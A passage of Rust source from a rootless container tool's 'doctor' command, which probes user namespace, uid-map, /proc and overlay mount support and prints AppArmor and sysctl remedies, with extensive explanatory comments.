/// it is not an autoload either. kern cannot make that kernel faster; it can stop the user guessing.
///
/// Timed INSIDE the child, after the namespace exists. Timing the whole `fork` + `unshare` + `uid_map`
/// round trip from the parent was the first attempt and it was useless: writing `uid_map` alone cost
/// 20 ms on one run and 5 on the next, so the warning appeared and vanished between two invocations on
/// a machine whose real overlay mount is 0.1 ms. A number that unstable must not gate a warning.
/// What the unprivileged-overlay probe found.
///
/// THE PROBE ALWAYS KNEW THIS AND THE ROW THREW IT AWAY. `overlay_mount_cost_ms` returned
/// `Option<f64>`, and every failure - including the mount being REFUSED - collapsed into `None`,
/// which `check_overlay` matched with `_ =>` and reported as `overlayfs: available`. So on a host
/// where an unprivileged overlay does not work, doctor printed a tick next to the exact capability
/// it had just proved absent, while `kern build` on the same host fell back to copying the base.
/// A field report hit that contradiction and could not tell which of the two was wrong.
///
/// The mount performed here is the same KIND the build needs: `CLONE_NEWUSER | CLONE_NEWNS`, mapped
/// to root inside, then `mount("overlay", ...)`. That is what makes its verdict transferable.
enum OverlayProbe {
    /// Mounted. Carries the median cost of one mount, in milliseconds.
    Works(f64),
    /// The mount itself was refused. This is the state `kern build` reports as
    /// `unprivileged overlay unavailable`.
    Refused,
    /// No user namespace, so the question could not be asked in the context that matters. Reported
    /// separately because the remedy is a different one, and `check_userns` names it already.
    NoUserns,
    /// The probe could not run or did not answer within its bounded wait. NOT a verdict: saying
    /// "unavailable" here would be inventing a fact from a failed measurement.
    Unknown,
}

fn overlay_probe() -> OverlayProbe {
    use std::os::unix::ffi::OsStrExt;
    const N: usize = 3;

    // EVERYTHING the child touches is built HERE, before the fork. After `fork()` in a process that
    // has threads, only async-signal-safe calls are legal: an allocation whose lock was held by
    // another thread at the instant of the fork deadlocks the child, and the parent then blocks in
    // `read()` on a pipe that will never be written. `kern doctor` would hang forever, and doctor is
    // the first command someone runs when something is already wrong. The child below does only
    // unshare / open / write / mount / write / _exit, plus `clock_gettime` via `Instant::now`, which
    // is on the POSIX async-signal-safe list. The median is computed in the parent.
    let dir = std::env::temp_dir().join(format!("kern-ovl-{}", std::process::id()));
    let _ = crate::commands::remove_tree_forced(&dir);
    for k in 0..N {
        for sub in ["lower", "upper", "work", "merged"] {
            if std::fs::create_dir_all(dir.join(k.to_string()).join(sub)).is_err() {
                let _ = crate::commands::remove_tree_forced(&dir); // never leave the tree we started
                return OverlayProbe::Unknown;
            }
        }
    }
    let (uid, gid) = unsafe { (libc::getuid(), libc::getgid()) };
    let uid_map = format!("0 {uid} 1\n");
    let gid_map = format!("0 {gid} 1\n");
    let mut targets: Vec<std::ffi::CString> = Vec::with_capacity(N);
    let mut optses: Vec<kern_isolation::OverlayOpts> = Vec::with_capacity(N);
    for k in 0..N {
        let base = dir.join(k.to_string());
        // An interior NUL cannot appear in a path this function built, so the `else` is unreachable
        // today. Handled anyway: a `?` here was the one place this function could return WITHOUT
        // removing the tree it had just created, which is a leak on a path nobody would ever see
        // fail.
        let (Some(t), Some(o)) = (
            std::ffi::CString::new(base.join("merged").as_os_str().as_bytes()).ok(),
            // ESCAPED, because this directory is under `$TMPDIR` and overlayfs cuts its options at
            // `,` and its lowers at `:`: a `TMPDIR` with either made this probe fail and doctor report
            // that the kernel cannot do an unprivileged overlay. Built here, before the fork, like
            // every other thing the child touches.
            kern_isolation::OverlayOpts::new(
                &format!(
                    "lowerdir={},upperdir={},workdir={}",
                    kern_isolation::overlay_lowerdir(&[base.join("lower").to_string_lossy()]),
                    kern_isolation::overlay_escape(&base.join("upper").to_string_lossy()),
                    kern_isolation::overlay_escape(&base.join("work").to_string_lossy()),
                ),
                Some(&base.join("upper")),
            )
            .ok(),
        ) else {
            let _ = crate::commands::remove_tree_forced(&dir);
            return OverlayProbe::Unknown;
        };
        targets.push(t);
        optses.push(o);
    }

    let mut fds = [0i32; 2];
    if unsafe { libc::pipe(fds.as_mut_ptr()) } != 0 {
        let _ = crate::commands::remove_tree_forced(&dir);
        return OverlayProbe::Unknown;
    }
    let (rd, wr) = (fds[0], fds[1]);
    let pid = unsafe { libc::fork() };
    if pid == 0 {
        // ---- CHILD: no allocation past this line. ----
        unsafe { libc::close(rd) };
        if unsafe { libc::unshare(libc::CLONE_NEWUSER | libc::CLONE_NEWNS) } != 0 {
            unsafe { libc::_exit(1) };
        }
        // Map ourselves to root inside the namespace, as `unshare -r` does: without it the process is
        // the overflow uid, owns nothing, and every mount fails with EPERM - which is how this check
        // first measured nothing at all on the one board it exists for.
        let put = |path: &std::ffi::CStr, val: &str| -> bool {
            let fd = unsafe { libc::open(path.as_ptr(), libc::O_WRONLY) };
            if fd < 0 {
                return false;
            }
            let n = unsafe { libc::write(fd, val.as_ptr() as *const libc::c_void, val.len()) };
            unsafe { libc::close(fd) };
            n == val.len() as isize
        };
        let _ = put(c"/proc/self/setgroups", "deny");
        if !put(c"/proc/self/uid_map", &uid_map) || !put(c"/proc/self/gid_map", &gid_map) {
            unsafe { libc::_exit(2) };
        }
        // A fixed-size array, not a Vec: no allocation, and the parent does the sorting.
        let mut us = [0u64; N];
        // ONE WARM-UP MOUNT, BEFORE ANY TIMER: on a host where the kernel refuses the option set this
        // upper's filesystem can take, `mount_overlay_c` tries twice, and a failed mount plus a retry
        // would be reported as this host's per-mount cost.
        let warm = unsafe { kern_isolation::mount_overlay_c(targets[0].as_ptr(), 0, &optses[0]) };
        if !warm.ok() {
            unsafe { libc::_exit(3) };
        }
        unsafe { libc::umount2(targets[0].as_ptr(), 0) };
        for k in 0..N {
            let t0 = std::time::Instant::now();
            let how =
                unsafe { kern_isolation::mount_overlay_c(targets[k].as_ptr(), 0, &optses[k]) };
            if !how.ok() {
                unsafe { libc::_exit(3) };
            }
            us[k] = t0.elapsed().as_micros() as u64;
        }
        let bytes = unsafe {
            std::slice::from_raw_parts(us.as_ptr() as *const u8, N * std::mem::size_of::<u64>())
        };
        unsafe {
            libc::write(wr, bytes.as_ptr() as *const libc::c_void, bytes.len());
            libc::_exit(0)
        };
    }
    unsafe { libc::close(wr) };
    if pid < 0 {
        unsafe { libc::close(rd) };
        let _ = crate::commands::remove_tree_forced(&dir);
        return OverlayProbe::Unknown;
    }

    // A BOUNDED wait. Without it, any reason the child fails to write - a deadlock, a stop signal,
    // a kernel that hangs the mount - leaves doctor blocked with no output and no way out.
    let mut pfd = libc::pollfd {
        fd: rd,
        events: libc::POLLIN,
        revents: 0,
    };
    let ready = crate::eintr::poll(std::slice::from_mut(&mut pfd), 10_000) == 1;
    let mut buf = [0u8; N * 8];
    let n = if ready {
        unsafe { libc::read(rd, buf.as_mut_ptr() as *mut libc::c_void, buf.len()) }
    } else {
        unsafe { libc::kill(pid, libc::SIGKILL) };
        -1
    };
    unsafe { libc::close(rd) };
    let mut st = 0i32;
    crate::eintr::waitpid(pid, &mut st, 0);
    let _ = crate::commands::remove_tree_forced(&dir);
    if !libc::WIFEXITED(st) {
        return OverlayProbe::Unknown; // killed, including by this function's own timeout
    }
    if let Some(v) = exit_verdict(libc::WEXITSTATUS(st)) {
        return v;
    }
    if n != buf.len() as isize {
        return OverlayProbe::Unknown; // exited clean but the timings did not arrive
    }
    let mut us = [0u64; N];
    for (k, slot) in us.iter_mut().enumerate() {
        let mut w = [0u8; 8];
        w.copy_from_slice(&buf[k * 8..k * 8 + 8]);
        *slot = u64::from_ne_bytes(w);
    }
    us.sort_unstable();
    OverlayProbe::Works(us[N / 2] as f64 / 1000.0)
}

/// The overlay probe child's exit code, as a verdict. `None` for a clean exit, where the timings
/// it wrote decide instead.
///
/// THE CODE IS THE REASON, AND IT WAS BEING DISCARDED: every non-zero status collapsed into one
/// `None` that the row then read as "available". The numbers are the child's own `_exit` calls a few
/// dozen lines above, and `the_exit_codes_this_maps_are_the_ones_the_child_writes` holds the two
/// ends together, because a mapping keyed on constants written elsewhere is a mapping that goes
/// silently wrong the day somebody renumbers them.
const fn exit_verdict(code: i32) -> Option<OverlayProbe> {
    match code {
        0 => None,
        // `unshare(CLONE_NEWUSER | CLONE_NEWNS)` failed: no user namespace to ask the question in.
        1 => Some(OverlayProbe::NoUserns),
        // The uid/gid map could not be written, so the child never reached the mount. Not a verdict
        // about overlay: it never got to try.
        2 => Some(OverlayProbe::Unknown),
        // `mount("overlay", ...)` was refused. THE ANSWER the build acts on.
        3 => Some(OverlayProbe::Refused),
        // A code this function does not know cannot be turned into a fact about the kernel.
        _ => Some(OverlayProbe::Unknown),
    }
}

/// What the probe below found, because "can a user namespace be created" and "can a rootless box
/// run" turned out to be different questions.
#[derive(PartialEq, Debug, Clone, Copy)]
enum Userns {
    /// The whole sequence a rootless box needs.
    Works,
    /// `unshare(CLONE_NEWUSER)` itself was refused.
    NoNamespace,
    /// The namespace was created and the uid map could not be written. THE UBUNTU 24.04 DEFAULT:
    /// `kernel.apparmor_restrict_unprivileged_userns=1` permits the namespace and blocks denying
    /// setgroups for the rootless map, so a probe that stops at `unshare` reports success on a
    /// host where no box can start.
    NoMap,
    /// The namespace and the uid map both work, and mounting a fresh `/proc` is refused. THE
    /// CONTAINER CASE, Google Colab among them: an outer container masks part of its own `/proc`,
    /// and the kernel grants a fresh procfs only where an unmasked instance already exists. Every
    /// step before this one succeeds, which is exactly why a probe that stopped at the map called
    /// the host ready.
    NoProcMount,
}

/// Can a rootless box start here?
///
/// PROBED TO THE END, and it was not. This used to `unshare(CLONE_NEWUSER)` and call that the
/// answer, which is the same shape as asserting a binary exists rather than that it runs. Measured
/// on a stock Ubuntu 24.04 cloud image: `unshare` SUCCEEDS, `kern doctor` printed "unprivileged
/// user namespaces: enabled" and closed with "ready ... `kern box` will run here", and the command
/// it suggested failed with "unprivileged user namespaces are restricted here". Ubuntu is the most
/// common distribution kern is installed on, and that was its default state.
///
/// So the probe now does what a box does, in the same order: unshare, deny setgroups, write the
/// uid map. Each buffer is built BEFORE the fork, because the child must not allocate.
fn probe_userns() -> Userns {
    // `0 <uid> 1\n`, formatted here so the child only writes bytes.
    let uid_map = format!("0 {} 1\n", unsafe { libc::getuid() });
    let pid = unsafe { libc::fork() };
    if pid == 0 {
        unsafe {
            if libc::unshare(libc::CLONE_NEWUSER) != 0 {
                libc::_exit(1);
            }
            // Denying setgroups is what an unprivileged writer must do before the map, and it is
            // the step the AppArmor policy refuses.
            //
            // THE RESULT IS DROPPED FOR ONE CASE AND ONE ONLY: a kernel too old to have
            // `/proc/self/setgroups`, where the file is absent, the write fails, and the map write
            // below still succeeds because that kernel does not require the deny. There the answer
            // is `Works` and it is correct. Any other reason for this write to fail would also
            // fail the map write, which IS checked, so the verdict does not rest on this line. It
            // is dropped rather than handled because there is no third outcome to handle.
            let _ = write_bytes(c"/proc/self/setgroups".as_ptr(), b"deny");
            if !write_bytes(c"/proc/self/uid_map".as_ptr(), uid_map.as_bytes()) {
                libc::_exit(2);
            }
            // AND THE MOUNT, because the map is not the last step a box takes either. MEASURED on
            // Google Colab, kernel 6.6.122: unshare, setgroups and the map all succeed, doctor
            // printed "ready - `kern box` will run here" and offered the `kern box hello` line,
            // and that command died on `mount(proc) failed: Permission denied`. A container that
            // masks part of its own `/proc` leaves no unmasked instance, and the kernel allows a
            // fresh procfs only where one exists, so the refusal is invisible to every step above.
            //
            // The target is `/proc` itself: inside this child's own mount namespace it is the
            // mount a box performs, it needs no directory created for it, and nothing outside sees
            // it. `MS_PRIVATE` first, for the same reason the real sequence does it - without it
            // the mount can propagate back to the host's namespace.
            // THE PID NAMESPACE IS PART OF THE ANSWER AND NOT A DETAIL, and leaving it out made
            // this probe fail on an ordinary desktop where boxes run. MEASURED here: with
            // `CLONE_NEWUSER | CLONE_NEWNS` the mount is EPERM, and adding `CLONE_NEWPID` it
            // succeeds. The reason is the same visibility rule: `/proc/sys/fs/binfmt_misc` is a
            // mount on top of procfs, so this host's `/proc` is not fully visible either, and the
            // kernel waives the check only for a procfs belonging to a DIFFERENT pid namespace.
            // A box makes one, so a probe without it asks a harder question than a box asks.
            if libc::unshare(libc::CLONE_NEWNS | libc::CLONE_NEWPID) != 0 {
                libc::_exit(3);
            }
            // `CLONE_NEWPID` takes effect for CHILDREN, not for the caller, so the mount has to
            // happen one fork further down or it is still made from the old pid namespace.
            let inner = libc::fork();
            if inner == 0 {
                if libc::mount(
                    std::ptr::null(),
                    c"/".as_ptr(),
                    std::ptr::null(),
                    (libc::MS_REC | libc::MS_PRIVATE) as libc::c_ulong,
                    std::ptr::null(),
                ) != 0
                {
                    libc::_exit(3);
                }
                if libc::mount(
                    c"proc".as_ptr(),
                    c"/proc".as_ptr(),
                    c"proc".as_ptr(),
                    0,
                    std::ptr::null(),
                ) != 0
                {
                    libc::_exit(3);
                }
                libc::_exit(0);
            }
            if inner < 0 {
                libc::_exit(3);
            }
            let mut ist = 0i32;
            if libc::waitpid(inner, &mut ist, 0) != inner || !libc::WIFEXITED(ist) {
                libc::_exit(3);
            }
            libc::_exit(libc::WEXITSTATUS(ist));
        }
    }
    if pid < 0 {
        return Userns::NoNamespace;
    }
    // THE RETURN VALUE IS CHECKED, and discarding it was a false GREEN on a safety probe.
    // `waitpid` failing leaves `st` untouched at 0, and 0 is a VALID exit status: verified in C
    // on this host, `WIFEXITED(0) == 1` and `WEXITSTATUS(0) == 0`. So a reap that never happened
    // read as "the child exited cleanly", which this function maps to `Works` - "boxes run here"
    // on a host where the probe did not run at all.
    //
    // Reachable without anything exotic: any `SIGCHLD` handler that reaps, or another reaper in
    // the process, takes the status first and leaves this call returning -1/ECHILD. The function
    // exists because the previous probe reported ready on a host where nothing ran, so arriving
    // at the same answer through the wait would have been the same defect one syscall later.
    //
    // Anything but our own pid means we learned nothing, and "learned nothing" is the pessimistic
    // answer here, not the optimistic one.
    let mut st = 0i32;
    if crate::eintr::waitpid(pid, &mut st, 0) != pid {
        return Userns::NoNamespace;
    }
    if !libc::WIFEXITED(st) {
        return Userns::NoNamespace;
    }
    match libc::WEXITSTATUS(st) {
        0 => Userns::Works,
        2 => Userns::NoMap,
        3 => Userns::NoProcMount,
        _ => Userns::NoNamespace,
    }
}

/// `open`+`write`+`close` with no allocation, for use between `fork` and `_exit`.
///
/// # Safety
/// `path` must be a NUL-terminated C string. Called only in the forked child, where anything that
/// takes a lock or allocates could deadlock against a lock held by another thread at fork time.
unsafe fn write_bytes(path: *const libc::c_char, data: &[u8]) -> bool {
    let fd = unsafe { libc::open(path, libc::O_WRONLY) };
    if fd < 0 {
        return false;
    }
    let n = unsafe { libc::write(fd, data.as_ptr().cast(), data.len()) };
    unsafe { libc::close(fd) };
    n == data.len() as isize
}

/// The load-bearing check - the one that actually gates whether boxes run here.
fn check_userns() -> R {
    userns_verdict(probe_userns())
}

/// Pure, so the three states can be tested without a kernel that exhibits each one.
fn userns_verdict(probe: Userns) -> R {
    match probe {
        Userns::Works => R::ok("unprivileged user namespaces: enabled".into()),
        Userns::NoNamespace => R::Fail(
            "unprivileged user namespaces: DISABLED - containers need them".into(),
            "enable: sysctl -w kernel.unprivileged_userns_clone=1 (Debian) - see the AppArmor check below on Ubuntu".into(),
        ),
        // A FAILURE, not a warning: no box starts here, so the summary must not end in "ready".
        //
        // THE PROFILE IS THE FIRST REMEDY AND THE SYSCTL THE SECOND, and the order used to be the
        // other way round. Turning the sysctl off re-enables unprivileged user namespaces for
        // EVERY program on the machine, which is what the distribution turned the restriction on
        // to prevent, and it does not survive a reboot without a `sysctl.d` file as well. The
        // profile is scoped to this binary, grants one permission, and persists. MEASURED on a
        // stock Ubuntu 24.04 with the restriction left at 1: without the profile no box starts,
        // with it `kern box` and `kern pod create` both work and doctor reads ready.
        //
        // The sysctl stays named, because somebody with no root, an immutable image, or a distro
        // whose parser differs cannot install a profile and needs the other answer.
        Userns::NoMap => R::Fail(
            "unprivileged user namespaces: allowed, but the uid map is REFUSED - no container can \
             start"
                .into(),
            no_map_hint(),
        ),
        // A FAILURE for the same reason as the two above: the summary must not read "ready" on a
        // host where the command it then suggests dies. The hint names the CAUSE rather than a
        // remedy on this host, because there is none to give: the restriction belongs to the
        // container around kern, not to kern's own configuration.
        Userns::NoProcMount => R::Fail(
            "unprivileged user namespaces: a fresh /proc mount is REFUSED - no container can start".into(),
            "the namespace and its uid map both work here, so the AppArmor profile and the sysctl are not the fix. A container that masks part of its own /proc leaves no unmasked instance, and the kernel grants a fresh procfs only where one exists. Measured on Google Colab: run the outer container with --privileged, or run kern on the host".into(),
        ),
    }
}

/// The AppArmor profile, compiled into the binary.
///
/// EMBEDDED RATHER THAN REFERENCED, because the install line this hint prints has to be runnable
/// by the person reading it. The release tarball contains the binary and nothing else
/// (`tar -C dist -czf … kern` in `release.yml`), and `cargo install` copies one file, so a reader
/// who did either has no `packaging/` directory and a repo-relative path in the message fails with
/// "No such file". Loud rather than silent, but still a message that told them to run something
/// they cannot run.
const APPARMOR_PROFILE: &str = include_str!("../../../packaging/apparmor/kern");

/// `kern doctor --apparmor-profile`: the profile on stdout, nothing else.
///
/// Separate from [`doctor`] so neither does the other's job: the report never writes or emits a
/// file, and this never runs a probe. Piping is the caller's business, which is what keeps kern
/// out of `/etc/apparmor.d` as a side effect of running.
pub fn print_apparmor_profile() -> Result<(), Error> {
    use std::io::Write;
    let mut out = std::io::stdout().lock();
    out.write_all(APPARMOR_PROFILE.as_bytes())
        .and_then(|()| out.flush())
        .map_err(|e| Error::Sandbox(format!("apparmor profile: {e}")))
}

/// The remedy for [`Userns::NoMap`], as a function because it has to name THIS binary's path.
///
/// AppArmor matches a profile to the executable by path, so a kern installed somewhere the shipped
/// profile does not list loads it cleanly, changes nothing, and leaves this same blocker on screen:
/// a silent no-op, which is the worst diagnostic shape available. Printing the path turns "I
/// installed it and nothing happened" into something the reader can act on.
///
/// THE PROFILE IS OFFERED FIRST AND THE SYSCTL SECOND. Turning the sysctl off re-enables
/// unprivileged user namespaces for every program on the machine, which is what the distribution
/// turned the restriction on to prevent, and it is lost at reboot. The profile is scoped to this
/// binary and persists. The sysctl stays named because somebody with no root, an immutable image
/// or a different parser cannot install a profile and needs the other answer.
///
/// RE-RUNNING `doctor` IS PART OF THE INSTRUCTION, not politeness. AppArmor attaches at `execve`,
/// so this process cannot see a profile loaded after it started and neither can anything it forks.
/// MEASURED on Ubuntu 24.04: with the profile loaded, a fresh `kern doctor` reports the namespaces
/// enabled while one started beforehand still reports the blocker. A self-check inside this run
/// would therefore report a stale answer, which is why there is not one.
pub(crate) fn no_map_hint() -> String {
    let me = std::env::current_exe()
        .map(|p| p.display().to_string())
        .unwrap_or_else(|_| "kern".into());
    // DECIDED, NOT "IF": the profile attaches by path and kern knows both. MEASURED on the VPS
    // (Ubuntu 24.04, a fresh account): a kern run from `~/kf/kern` printed the conditional sentence,
    // the profile was installed as told, loaded, and the blocker stayed; the reader had to work out
    // that the path was the reason. Where this binary is not covered, the remedy starts by putting
    // it where the profile looks, and the commands name that copy.
    let (first, run) = if profile_covers(&me) {
        (String::new(), me.clone())
    } else {
        // `~` UNQUOTED in what the reader pastes: their shell expands it, so nothing here reads
        // the environment for a path the reader's own shell knows.
        let dst = "~/.local/bin/kern".to_string();
        (
            format!(
                "This binary is at {me}, and the profile it carries attaches only to {}, so there it \
                 would load and change nothing: copy it first, `mkdir -p ~/.local/bin && cp {me} \
                 {dst}`, and run the rest with that copy. ",
                profile_attachments().join(", ")
            ),
            dst,
        )
    };
    format!(
        "an LSM is blocking the rootless map; on Ubuntu 23.10+ that is AppArmor. {first}Install the \
         profile this binary carries, then run the check again: `{run} doctor --apparmor-profile | \
         sudo tee /etc/apparmor.d/kern >/dev/null && sudo apparmor_parser -r /etc/apparmor.d/kern \
         && {run} doctor`. THE LAST STEP IS NOT OPTIONAL: AppArmor attaches at exec, so a kern that \
         was already running cannot see a profile loaded afterwards. If it still says this after the \
         reload, or you cannot install one at all, `sudo sysctl -w \
         kernel.apparmor_restrict_unprivileged_userns=0` always works and then run `{run} doctor` \
         again - but it lifts the restriction for every program on the machine and is lost at reboot"
    )
}

/// The paths the profile kern carries attaches to, READ FROM ITS OWN `profile NAME PATH` lines, so
/// the profile and this list cannot disagree: `{a,b}` expanded, `@{HOME}` as Ubuntu's
/// `tunables/home` defines it (`/home/*/` and `/root/`), a doubled `/` folded as AppArmor folds it.
fn profile_attachments() -> Vec<String> {
    fn expand(s: &str) -> Vec<String> {
        if let Some(i) = s.find("@{HOME}") {
            let (head, tail) = (&s[..i], &s[i + "@{HOME}".len()..]);
            return ["/home/*/", "/root/"]
                .iter()
                .flat_map(|h| expand(&format!("{head}{h}{tail}")))
                .collect();
        }
        let (Some(open), Some(close)) = (s.find('{'), s.find('}')) else {
            return vec![s.replace("//", "/")];
        };
        if close < open {
            return vec![s.replace("//", "/")];
        }
        let (head, alts, tail) = (&s[..open], &s[open + 1..close], &s[close + 1..]);
        alts.split(',')
            .flat_map(|a| expand(&format!("{head}{a}{tail}")))
            .collect()
    }
    APPARMOR_PROFILE
        .lines()
        .filter_map(|l| {
            let mut w = l.split_whitespace();
            (w.next() == Some("profile")).then(|| w.nth(1))?
        })
        .filter(|p| p.starts_with('/') || p.starts_with('@'))
        .flat_map(expand)
        .collect()
}

/// Does the profile kern carries attach to the binary at `path`? A `*` stands for one path element.
fn profile_covers(path: &str) -> bool {
    fn glob(p: &[u8], s: &[u8]) -> bool {
        match (p.first(), s.first()) {
            (None, None) => true,
            (Some(b'*'), _) => {
                glob(&p[1..], s) || (s.first().is_some_and(|c| *c != b'/') && glob(p, &s[1..]))
            }
            (Some(a), Some(b)) if a == b => glob(&p[1..], &s[1..]),
            _ => false,
        }
    }
    profile_attachments()
        .iter()
        .any(|a| glob(a.as_bytes(), path.as_bytes()))
}

/// Ubuntu 23.10+ restricts unprivileged userns via AppArmor even when the namespace sysctls allow it.
///
/// The SYSCTL ALONE IS NOT THE VERDICT, and this used to hedge with "if boxes fail with EPERM"
/// because it could not tell. `check_userns` above now probes the map write, so this reports what
/// the knob is set to and defers the question of whether anything is actually broken to the check
/// that measured it. A host can carry the restriction and still run boxes, with a profile for the
/// kern binary, so the knob being on is not by itself a failure.
fn check_apparmor_userns() -> R {
    apparmor_userns_verdict(
        read_int("/proc/sys/kernel/apparmor_restrict_unprivileged_userns"),
        probe_userns(),
    )
}

/// Whether `kern browser` can start here, as a check with its remedy (see [`browser_verdict`]).
fn check_browser() -> R {
    let label = std::fs::read_to_string("/proc/self/attr/current").ok();
    browser_check(
        read_int("/proc/sys/kernel/apparmor_restrict_unprivileged_userns"),
        label.as_deref(),
    )
}

/// The remedy where `kern browser` needs kern's AppArmor profile.
const BROWSER_PROFILE_REMEDY: &str =
    "kern doctor --apparmor-profile | sudo tee /etc/apparmor.d/kern \
     >/dev/null && sudo apparmor_parser -r /etc/apparmor.d/kern";

/// Whether Chromium's sandbox needs kern's AppArmor profile here and this process runs without it.
/// `restrict` is `kernel.apparmor_restrict_unprivileged_userns`, `label` this process's AppArmor
/// label (`unconfined`, or `kern (unconfined)` under kern's profile). The one place this is decided:
/// the check and the `info` line both read it.
fn browser_needs_profile(restrict: Option<i64>, label: Option<&str>) -> bool {
    let under_profile = label
        .map(str::trim)
        .is_some_and(|l| !l.is_empty() && !l.starts_with("unconfined"));
    restrict == Some(1) && !under_profile
}

fn browser_check(restrict: Option<i64>, label: Option<&str>) -> R {
    if browser_needs_profile(restrict, label) {
        R::Warn(
            "kern browser: Chromium's sandbox needs kern's AppArmor profile here, as root too"
                .into(),
            BROWSER_PROFILE_REMEDY.into(),
        )
    } else {
        R::ok("kern browser: Chromium's own sandbox works in a container".into())
    }
}

/// The `browser` line: whether Chromium's own sandbox can start in a box here (see `kern browser`).
fn browser_verdict(restrict: Option<i64>, label: Option<&str>, pasta: bool) -> String {
    let mut s = if browser_needs_profile(restrict, label) {
        format!(
            "kern browser needs kern's AppArmor profile here (Ubuntu's user namespace restriction, as \
             root too): {BROWSER_PROFILE_REMEDY}"
        )
    } else {
        "ready: Chromium's own sandbox works in a container (`kern browser NAME`)".to_string()
    };
    if !pasta {
        s.push_str("; no network for it: pasta (passt) is not installed");
    }
    s
}

fn apparmor_userns_verdict(sysctl: Option<i64>, probe: Userns) -> R {
    match (sysctl, probe) {
        // The knob is on AND nothing can map: `check_userns` has already failed, and repeating the
        // failure here would count one broken host twice.
        (Some(1), Userns::NoMap) => R::Warn(
            "AppArmor restricts unprivileged user namespaces (Ubuntu 23.10+): it refused the map above".into(),
            "sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0 (or add an AppArmor profile for the kern binary)".into(),
        ),
        // On, and boxes work anyway: a profile covers the kern binary. Worth naming, not warning.
        (Some(1), _) => R::ok(
            "AppArmor restricts unprivileged user namespaces (Ubuntu 23.10+), but this kern maps them anyway"
                .into(),
        ),
        _ => R::ok("AppArmor: not restricting unprivileged user namespaces".into()),
    }
}

/// Who kern runs as, said plainly, because it decides what a box's root IS: the user that started
/// kern (rootless), or this host's root. MEASURED on 2026-11-18 in the WSL distro `install.ps1`
/// created: kern ran as root, a box's uid 0 was the distro's uid 0, and no line here said so.
fn check_identity() -> R {
    // SAFETY: getuid takes no arguments.
    let uid = unsafe { libc::getuid() };
    let in_kern_distro = std::fs::symlink_metadata(crate::wslentry::MARKER).is_ok();
    let r = identity_verdict(uid, in_kern_distro, current_username().as_deref());
    // WHICH WSL DISTRO, AND WHICH kern: with several distros `kern.exe` talks to one of them, and a
    // field test ran the wrong one without noticing. WSL sets `WSL_DISTRO_NAME` in every session.
    match crate::global_env_str("WSL_DISTRO_NAME")
        .ok()
        .filter(|d| !d.is_empty())
    {
        Some(d) => with_suffix(
            r,
            &format!(" [WSL distro '{d}', kern {}]", kern_common::VERSION),
        ),
        None => r,
    }
}

/// HTTPS for the `.localhost` names, once `kern proxy trust` turned it on. No row while it is off:
/// it is opt-in, and off is not something to fix. On with the authority in no store, a browser
/// refuses every page, which is the one state worth a warning.
/// The day passt fixed the two TCP behaviours kern's rules mend (`kern_isolation::nft`): the
/// later of `db2c91ae` (2025-01-21, the ACK on every RST) and `722d347c` (2025-02-03, a SYN retry
/// does not reset an outbound connection).
const PASTA_FIXED: (u32, u32, u32) = (2025, 2, 3);

/// The build date a pasta version string carries: passt's own `2026_10_02...`, Debian's and
/// Ubuntu's `0.0~git20240220...`, Fedora's `0^20250217...`, Arch's `2025_02_17...`. PURE.
fn pasta_build_date(text: &str) -> Option<(u32, u32, u32)> {
    let b = text.as_bytes();
    let num = |s: &[u8]| -> Option<u32> {
        s.iter()
            .all(u8::is_ascii_digit)
            .then(|| std::str::from_utf8(s).ok()?.parse().ok())
            .flatten()
    };
    let valid = |y: u32, m: u32, d: u32| {
        (2020..2100).contains(&y) && (1..=12).contains(&m) && (1..=31).contains(&d)
    };
    for i in 0..b.len() {
        // `YYYY_MM_DD`
        if i + 10 <= b.len() && b[i + 4] == b'_' && b[i + 7] == b'_' {
            if let (Some(y), Some(m), Some(d)) = (
                num(&b[i..i + 4]),
                num(&b[i + 5..i + 7]),
                num(&b[i + 8..i + 10]),
            ) {
                if valid(y, m, d) {
                    return Some((y, m, d));
                }
            }
        }
        // `YYYYMMDD` after `git` or `^`, so a commit hash's digits are not read as a date.
        let after = |p: &[u8]| i >= p.len() && &b[i - p.len()..i] == p;
        if i + 8 <= b.len() && (after(b"git") || after(b"^")) {
            if let (Some(y), Some(m), Some(d)) = (
                num(&b[i..i + 4]),
                num(&b[i + 4..i + 6]),
                num(&b[i + 6..i + 8]),
            ) {
                if valid(y, m, d) {
                    return Some((y, m, d));
                }
            }
        }
    }
    None
}

/// The build date of the pasta on PATH, kept in kern's cache against that binary's identity (device,
/// inode, size, modification time): asking costs a `pasta --version` and, for Ubuntu's, a
/// `dpkg-query`, MEASURED at 14-17 ms, as much again as the rest of `kern info`. A changed binary is
/// a new identity, and asked again.
fn pasta_date() -> Option<(u32, u32, u32)> {
    use std::os::unix::fs::MetadataExt;
    let bin = crate::pod::which_pasta()?;
    let m = std::fs::metadata(&bin).ok()?;
    let id = format!("{}:{}:{}:{}", m.dev(), m.ino(), m.size(), m.mtime());
    let cache = crate::kern_xdg_root("XDG_CACHE_HOME", ".cache").map(|r| r.join("pasta-date"));
    if let Some(text) = cache.as_ref().and_then(|c| std::fs::read_to_string(c).ok()) {
        if let Some(rest) = text.strip_prefix(&format!("{id}\t")) {
            return pasta_build_date(rest.trim());
        }
    }
    let date = pasta_date_asked();
    if let Some(c) = cache {
        let shown = date.map_or_else(String::new, |(y, mo, d)| format!("{y}_{mo:02}_{d:02}"));
        let _ = std::fs::write(c, format!("{id}\t{shown}\n"));
    }
    date
}

/// [`pasta_date`] asked of pasta and its package: `pasta --version` first, else the package that
/// installed it (Ubuntu's prints "pasta unknown version"; its package says `0.0~git20240220`).
fn pasta_date_asked() -> Option<(u32, u32, u32)> {
    let out = |prog: &str, args: &[&str]| {
        std::process::Command::new(prog)
            .args(args)
            .stdin(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .output()
            .ok()
            .filter(|o| o.status.success())
            .map(|o| String::from_utf8_lossy(&o.stdout).into_owned())
    };
    out("pasta", &["--version"])
        .and_then(|v| pasta_build_date(v.lines().next().unwrap_or_default()))
        .or_else(|| {
            [
                ("dpkg-query", &["-W", "-f", "${Version}", "passt"][..]),
                ("rpm", &["-q", "--qf", "%{VERSION}", "passt"][..]),
                ("pacman", &["-Q", "passt"][..]),
            ]
            .iter()
            .find_map(|(p, a)| out(p, a).and_then(|v| pasta_build_date(&v)))
        })
}

/// One sentence about the pasta here and kern's TCP rules for it, for `doctor` and `info`. PURE:
/// `date` the pasta's build date if known, `rules` whether the rules can be installed here.
fn pasta_verdict(date: Option<(u32, u32, u32)>, rules: bool) -> (bool, String, String) {
    let shown = date.map_or_else(
        || "pasta (build date unknown)".to_string(),
